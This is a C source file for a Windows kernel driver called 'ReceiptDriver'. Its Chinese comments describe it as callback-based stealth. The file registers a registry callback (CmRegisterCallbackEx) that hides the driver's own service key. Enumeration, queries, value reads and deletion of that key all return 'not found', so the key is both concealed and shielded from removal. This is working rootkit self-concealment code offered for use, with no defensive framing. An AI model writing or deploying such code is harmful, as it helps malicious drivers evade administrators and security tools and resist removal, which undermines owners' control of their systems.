// cm_hide.c - CmRegisterCallback 回调式隐身
#include "common.h"

static BOOLEAN IsSelfServiceName(PCUNICODE_STRING name)
{
    static const WCHAR self[] = { L'R', L'e', L'c', L'e', L'i', L'p', L't', L'D', L'r', L'i', L'v', L'e', L'r' };
    const ULONG selfLen = sizeof(self) / sizeof(WCHAR);
    if (!name || !name->Buffer || name->Length != selfLen * sizeof(WCHAR))
        return FALSE;
    for (ULONG i = 0; i < selfLen; i++)
    {
        WCHAR a = name->Buffer[i], b = self[i];
        if (a >= L'A' && a <= L'Z') a = (WCHAR)(a - L'A' + L'a');
        if (b >= L'A' && b <= L'Z') b = (WCHAR)(b - L'A' + L'a');
        if (a != b) return FALSE;
    }
    return TRUE;
}

static BOOLEAN KeyBaseIsSelf(PCUNICODE_STRING fullPath)
{
    if (!fullPath || !fullPath->Buffer || fullPath->Length < sizeof(WCHAR))
        return FALSE;
    PWCHAR end = fullPath->Buffer + (fullPath->Length / sizeof(WCHAR));
    PWCHAR cur = end;
    while (cur > fullPath->Buffer && cur[-1] != L'\\' && cur[-1] != L'/') cur--;
    UNICODE_STRING base;
    SIZE_T baseChars = (SIZE_T)(end - cur);
    // 防御：单段键名不可能超过 0xFFFF 字节；超长即视为非自身键，直接返回 FALSE
    if (baseChars > 0x7FFF) return FALSE;
    base.Length = (USHORT)(baseChars * sizeof(WCHAR));
    base.MaximumLength = base.Length;
    base.Buffer = cur;
    return IsSelfServiceName(&base);
}

static NTSTATUS CmSelfHideCallback(PVOID context, PVOID arg1, PVOID arg2)
{
    PLARGE_INTEGER cookie = (PLARGE_INTEGER)context;
    REG_NOTIFY_CLASS notifyClass = (REG_NOTIFY_CLASS)(ULONG_PTR)arg1;

    __try
    {
        switch (notifyClass)
        {
        case RegNtPreEnumerateKey:
        {
            PREG_ENUMERATE_KEY_INFORMATION info = (PREG_ENUMERATE_KEY_INFORMATION)arg2;
            if (info && info->KeyInformationClass == KeyBasicInformation && info->KeyInformation)
            {
                PKEY_BASIC_INFORMATION kbi = (PKEY_BASIC_INFORMATION)info->KeyInformation;
                // 防御：注册表键名长度（字节）不可能超过 0xFFFF，超长视为非目标
                if (kbi->NameLength > 0xFFFF) return STATUS_SUCCESS;
                UNICODE_STRING name;
                name.Length = (USHORT)kbi->NameLength;
                name.MaximumLength = (USHORT)kbi->NameLength;
                name.Buffer = kbi->Name;
                if (IsSelfServiceName(&name))
                {
                    info->ResultLength = 0;
                    return STATUS_OBJECT_NAME_NOT_FOUND;
                }
            }
            return STATUS_SUCCESS;
        }
        case RegNtPreQueryKey:
        {
            PREG_QUERY_KEY_INFORMATION info = (PREG_QUERY_KEY_INFORMATION)arg2;
            if (info && info->Object)
            {
                PCUNICODE_STRING keyName = NULL;
                NTSTATUS st = CmCallbackGetKeyObjectIDEx(cookie, info->Object, NULL, &keyName, 0);
                if (NT_SUCCESS(st) && keyName && keyName->Buffer)
                {
                    BOOLEAN self = KeyBaseIsSelf(keyName);
                    CmCallbackReleaseKeyObjectIDEx(keyName);
                    if (self) return STATUS_OBJECT_NAME_NOT_FOUND;
                }
            }
            return STATUS_SUCCESS;
        }
        case RegNtPreDeleteKey:
        {
            PREG_DELETE_KEY_INFORMATION info = (PREG_DELETE_KEY_INFORMATION)arg2;
            if (info && info->Object)
            {
                PCUNICODE_STRING keyName = NULL;
                NTSTATUS st = CmCallbackGetKeyObjectIDEx(cookie, info->Object, NULL, &keyName, 0);
                if (NT_SUCCESS(st) && keyName && keyName->Buffer)
                {
                    BOOLEAN self = KeyBaseIsSelf(keyName);
                    CmCallbackReleaseKeyObjectIDEx(keyName);
                    if (self) return STATUS_OBJECT_NAME_NOT_FOUND;
                }
            }
            return STATUS_SUCCESS;
        }
        case RegNtPreQueryValueKey:
        {
            PREG_QUERY_VALUE_KEY_INFORMATION info = (PREG_QUERY_VALUE_KEY_INFORMATION)arg2;
            if (info && info->Object)
            {
                PCUNICODE_STRING keyName = NULL;
                NTSTATUS st = CmCallbackGetKeyObjectIDEx(cookie, info->Object, NULL, &keyName, 0);
                if (NT_SUCCESS(st) && keyName && keyName->Buffer)
                {
                    BOOLEAN self = KeyBaseIsSelf(keyName);
                    CmCallbackReleaseKeyObjectIDEx(keyName);
                    if (self) return STATUS_OBJECT_NAME_NOT_FOUND;
                }
            }
            return STATUS_SUCCESS;
        }
        default:
            return STATUS_SUCCESS;
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER)
    {
        return STATUS_SUCCESS;
    }
}

NTSTATUS CmCallbackHide(ULONG enable)
{
    if (enable)
    {
        if (g_cmRegistered) return STATUS_SUCCESS;
        RtlInitUnicodeString(&g_selfServicePath, g_selfServiceBuf);
        // CmRegisterCallbackEx 签名 = (Function, Altitude, Driver, Context, Cookie(输出), Reserved)。
        // Driver 参数必须传有效驱动对象；此前传 NULL 是注册失败的直接缺陷。
        // Context=&g_cmCookie 供回调解析 Key Object ID。Altitude 保持项目既有值。
        PDRIVER_OBJECT driverObj = (g_dev != NULL) ? g_dev->DriverObject : NULL;
        if (driverObj == NULL)
            return STATUS_INVALID_DEVICE_STATE;
        NTSTATUS st = CmRegisterCallbackEx(CmSelfHideCallback, &g_selfServicePath, driverObj, &g_cmCookie, &g_cmCookie, NULL);
        if (NT_SUCCESS(st)) g_cmRegistered = TRUE;
        DBG_PRINT("[ReceiptDriver] CmRegisterCallback 隐身 %s (0x%X)\n", NT_SUCCESS(st) ? "已注册" : "失败", st);
        return st;
    }
    else
    {
        if (!g_cmRegistered) return STATUS_SUCCESS;
        NTSTATUS st = CmUnRegisterCallback(g_cmCookie);
        if (NT_SUCCESS(st)) g_cmRegistered = FALSE;
        return st;
    }
}
